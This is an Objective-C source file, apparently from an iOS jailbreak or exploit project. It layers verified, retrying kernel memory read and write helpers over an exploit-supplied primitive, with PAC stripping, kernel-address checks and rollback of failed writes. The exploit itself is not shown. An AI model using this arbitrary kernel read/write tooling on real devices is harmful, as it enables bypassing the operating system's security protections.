#import "krw_safe.h"

#import <mach/mach_time.h>
#import <stdlib.h>
#import <string.h>
#import <unistd.h>

static NSString *gKrwsLastError = @"";

static void KrwsSetError(NSString *message) {
    gKrwsLastError = [message copy] ?: @"";
}

static BOOL KrwsIsTransientMessage(NSString *message) {
    return [message containsString:@"no ANE resources"] ||
           [message containsString:@"transient"];
}

// Same backoff shape main.m's KRWReadRetry used: give the ANE unload queue a
// chance to drain, then retry.
static void KrwsBackoff(void) {
    krw_transport_quiesce(4000);
    usleep(300 * 1000);
}

BOOL krws_is_kernel_pointer(uint64_t address) {
    // Identical to krw_api.m's IsCanonicalKernelAddress: the MTE tag nibble
    // (bits 59:56) is normalised for the range check only.
    uint64_t normalized = address | 0x0f00000000000000ULL;
    return (normalized & 0xffff800000000000ULL) ==
        0xffff800000000000ULL;
}

uint64_t krws_strip_pac(uint64_t raw) {
    // lara-f2 krw_norm_ptr / main.m PFNorm parity: low 39 bits, sign extend.
    const uint64_t mask = 0x7fffffffffULL;
    uint64_t value = raw & mask;
    return (value & 0x4000000000ULL) ? (value | ~mask) : value;
}

NSString *krws_last_error(void) {
    return gKrwsLastError;
}

int krws_kread64(uint64_t address, uint64_t *value) {
    if (!value) return KRWStatusInvalidArgument;
    if ((address & 7) != 0) {
        KrwsSetError(@"krws_kread64 requires an aligned qword");
        return KRWStatusInvalidArgument;
    }
    if (!krws_is_kernel_pointer(address)) {
        KrwsSetError(@"krws_kread64 target is not a kernel address");
        return KRWStatusOutOfRange;
    }
    // 8 attempts, two identical reads. This is lara-f2's
    // ds_kread64_checked contract: a single read never leaves this tier.
    for (NSUInteger attempt = 0; attempt < 8; attempt++) {
        uint64_t first = 0, second = 0;
        int rc = krw_kreadbuf(address, &first, sizeof first);
        if (rc != KRWStatusOK) {
            if (KrwsIsTransientMessage(krw_last_error() ?: @"")) {
                KrwsBackoff();
            }
            continue;
        }
        rc = krw_kreadbuf(address, &second, sizeof second);
        if (rc != KRWStatusOK) {
            if (KrwsIsTransientMessage(krw_last_error() ?: @"")) {
                KrwsBackoff();
            }
            continue;
        }
        if (first == second) {
            *value = first;
            KrwsSetError(@"");
            return KRWStatusOK;
        }
        usleep(15 * 1000);
    }
    KrwsSetError([NSString stringWithFormat:
        @"krws_kread64 no two identical reads at 0x%016llx (last=%@)",
        address, krw_last_error() ?: @"?"]);
    return KRWStatusVerificationFailed;
}

int krws_kread32(uint64_t address, uint32_t *value) {
    if (!value) return KRWStatusInvalidArgument;
    uint64_t wordAddress = address & ~7ULL;
    uint64_t word = 0;
    int rc = krws_kread64(wordAddress, &word);
    if (rc != KRWStatusOK) return rc;
    *value = (uint32_t)(word >> ((address & 7) * 8));
    return KRWStatusOK;
}

int krws_kreadbuf(uint64_t address, void *output, size_t size) {
    if (size == 0) return KRWStatusOK;
    if (!output) {
        KrwsSetError(@"krws_kreadbuf null output");
        return KRWStatusInvalidArgument;
    }
    uint8_t *out = output;
    uint64_t cursor = address;
    size_t remaining = size;
    while (remaining != 0) {
        uint64_t wordAddress = cursor & ~7ULL;
        uint64_t word = 0;
        int rc = krws_kread64(wordAddress, &word);
        if (rc != KRWStatusOK) return rc;
        size_t offset = (size_t)(cursor - wordAddress);
        size_t take = MIN(sizeof(word) - offset, remaining);
        memcpy(out, (const uint8_t *)&word + offset, take);
        out += take;
        cursor += take;
        remaining -= take;
    }
    return KRWStatusOK;
}

int krws_kwrite64(uint64_t address, uint64_t value) {
    if ((address & 7) != 0) {
        KrwsSetError(@"krws_kwrite64 requires an aligned qword");
        return KRWStatusInvalidArgument;
    }
    if (!krws_is_kernel_pointer(address)) {
        KrwsSetError(@"krws_kwrite64 target is not a kernel address");
        return KRWStatusOutOfRange;
    }
    uint64_t original = 0;
    int rc = krws_kread64(address, &original);
    if (rc != KRWStatusOK) return rc;
    if (original == value) return KRWStatusOK;
    // 6 attempts with readback, lara-f2's ds_kwrite64_checked contract.
    for (NSUInteger attempt = 0; attempt < 6; attempt++) {
        int wrc = krw_kwritebuf(address, &value, sizeof value);
        if (wrc == KRWStatusOK) {
            uint64_t back = 0;
            if (krws_kread64(address, &back) == KRWStatusOK &&
                back == value) {
                KrwsSetError(@"");
                return KRWStatusOK;
            }
        } else if (KrwsIsTransientMessage(krw_last_error() ?: @"")) {
            KrwsBackoff();
            continue;
        }
        usleep(20 * 1000);
    }
    // Never leave a half-written qword behind: put the observed original back
    // before reporting the failure.
    (void)krw_kwritebuf(address, &original, sizeof original);
    KrwsSetError([NSString stringWithFormat:
        @"krws_kwrite64 readback mismatch at 0x%016llx (wanted 0x%016llx)",
        address, value]);
    return KRWStatusVerificationFailed;
}

int krws_kwrite32(uint64_t address, uint32_t value) {
    uint64_t wordAddress = address & ~7ULL;
    uint64_t word = 0;
    int rc = krws_kread64(wordAddress, &word);
    if (rc != KRWStatusOK) return rc;
    uint32_t shift = (uint32_t)((address & 7) * 8);
    uint64_t mask = (uint64_t)0xffffffffULL << shift;
    word = (word & ~mask) | ((uint64_t)value << shift);
    return krws_kwrite64(wordAddress, word);
}

int krws_kwritebuf(uint64_t address, const void *input, size_t size) {
    if (size == 0) return KRWStatusOK;
    if (!input) {
        KrwsSetError(@"krws_kwritebuf null input");
        return KRWStatusInvalidArgument;
    }
    uint64_t firstWord = address & ~7ULL;
    uint64_t lastWord = (address + size - 1) & ~7ULL;
    if (lastWord < firstWord) {
        KrwsSetError(@"krws_kwritebuf range overflow");
        return KRWStatusOutOfRange;
    }
    size_t wordCount = (size_t)((lastWord - firstWord) / 8) + 1;
    if (wordCount > (1U << 20)) {
        KrwsSetError(@"krws_kwritebuf range too large");
        return KRWStatusOutOfRange;
    }
    uint64_t *original = calloc(wordCount, sizeof(uint64_t));
    uint64_t *desired = calloc(wordCount, sizeof(uint64_t));
    if (!original || !desired) {
        free(original);
        free(desired);
        KrwsSetError(@"krws_kwritebuf allocation failed");
        return KRWStatusInvalidArgument;
    }
    int rc = KRWStatusOK;
    for (size_t i = 0; i < wordCount; i++) {
        rc = krws_kread64(firstWord + i * 8, &original[i]);
        if (rc != KRWStatusOK) break;
        desired[i] = original[i];
    }
    if (rc == KRWStatusOK) {
        size_t offset = (size_t)(address - firstWord);
        memcpy((uint8_t *)desired + offset, input, size);
        for (size_t i = 0; i < wordCount; i++) {
            if (desired[i] == original[i]) continue;
            rc = krws_kwrite64(firstWord + i * 8, desired[i]);
            if (rc != KRWStatusOK) {
                // A later word failed: restore every qword already changed.
                for (size_t j = 0; j < i; j++) {
                    if (desired[j] == original[j]) continue;
                    (void)krws_kwrite64(firstWord + j * 8, original[j]);
                }
                break;
            }
        }
    }
    free(original);
    free(desired);
    return rc;
}
